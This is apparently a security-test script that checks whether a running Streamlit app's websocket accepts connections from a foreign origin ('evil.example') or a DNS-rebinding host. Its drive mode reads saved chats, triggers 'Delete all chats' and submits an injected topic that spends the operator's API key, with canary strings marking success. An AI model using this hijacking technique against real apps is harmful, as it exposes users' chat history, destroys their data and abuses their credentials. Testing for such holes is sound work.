"""Cross-origin websocket to the running Streamlit app: can a foreign web origin drive it and read saved chats?"""
import asyncio, sys
import websockets
from streamlit.proto.BackMsg_pb2 import BackMsg
from streamlit.proto.ForwardMsg_pb2 import ForwardMsg
PORT=int(sys.argv[1])
async def recv_all(ws):
    out=[]; raw=[]
    try:
        while True:
            f=ForwardMsg(); f.ParseFromString(await asyncio.wait_for(ws.recv(),5)); raw.append(f); out.append(str(f))
    except asyncio.TimeoutError: pass
    return raw, "\n".join(out)
def widget_id(text, key):
    import re
    m=re.findall(r'id: "([^"]*-%s)"'%key, text); return m[0] if m else None
async def drive(ws, blob, t):
    # 1) click the saved chat in the sidebar -> read the report
    bid=widget_id(t,"hist_0")
    m=BackMsg(); w=m.rerun_script.widget_states.widgets.add(); w.id=bid; w.trigger_value=True
    await ws.send(m.SerializeToString()); _,t2=await recv_all(ws)
    print("    drive: clicked saved chat ->", "report text received:", "SECRET-REPORT-CANARY" in t2)
    # 2) click 'Delete all chats'
    did=widget_id(t2,"clear_hist") or widget_id(t,"clear_hist")
    m=BackMsg(); w=m.rerun_script.widget_states.widgets.add(); w.id=did; w.trigger_value=True
    await ws.send(m.SerializeToString()); _,t3=await recv_all(ws)
    print("    drive: clicked 'Delete all chats' -> history file now:", open("app/sessions/history.json").read()[:40])
    # 3) submit a research topic -> spends the operator's .env key
    import re
    cid=re.findall(r'chat_input \{\s*id: "([^"]+)"',t3) or re.findall(r'chat_input \{\s*id: "([^"]+)"',t)
    m=BackMsg(); w=m.rerun_script.widget_states.widgets.add(); w.id=cid[0]; w.chat_input_value.data="topic-injected-by-foreign-origin"
    await ws.send(m.SerializeToString()); _,t4=await recv_all(ws)
    import urllib.request, json
    log=json.load(urllib.request.urlopen("http://127.0.0.1:8731/_log"))
    print("    drive: LLM calls made with operator key for attacker topic:", sum(1 for c in log if "topic-injected-by-foreign-origin" in json.dumps(c.get("body"))))
    return t
async def attempt(origin, host=None):
    hdr={} 
    try:
        kw=dict(subprotocols=["streamlit"], origin=origin, open_timeout=10)
        if host: 
            import socket
            s=socket.create_connection(("127.0.0.1",PORT)); kw["sock"]=s; url=f"ws://{host}/_stcore/stream"
        else: url=f"ws://127.0.0.1:{PORT}/_stcore/stream"
        async with websockets.connect(url, **kw) as ws:
            m=BackMsg(); m.rerun_script.query_string=""
            await ws.send(m.SerializeToString())
            blob=[]
            try:
                while True:
                    f=ForwardMsg(); f.ParseFromString(await asyncio.wait_for(ws.recv(),4)); blob.append(str(f))
                    if f.WhichOneof("type")=="script_finished": break
            except asyncio.TimeoutError: pass
            t="\n".join(blob)
            if "--drive" in sys.argv:
                t = await drive(ws, blob, t)
            print(f"  origin={origin} host={host}: ACCEPTED, {len(blob)} messages; saved-chat topic visible: {'SECRET-TOPIC-CANARY' in t}; report text visible: {'SECRET-REPORT-CANARY' in t}")
    except Exception as e:
        print(f"  origin={origin} host={host}: REFUSED ({type(e).__name__}: {str(e)[:80]})")
async def main():
    await attempt("http://evil.example")
    await attempt(f"http://rebind.example:{PORT}", host=f"rebind.example:{PORT}")
asyncio.run(main())
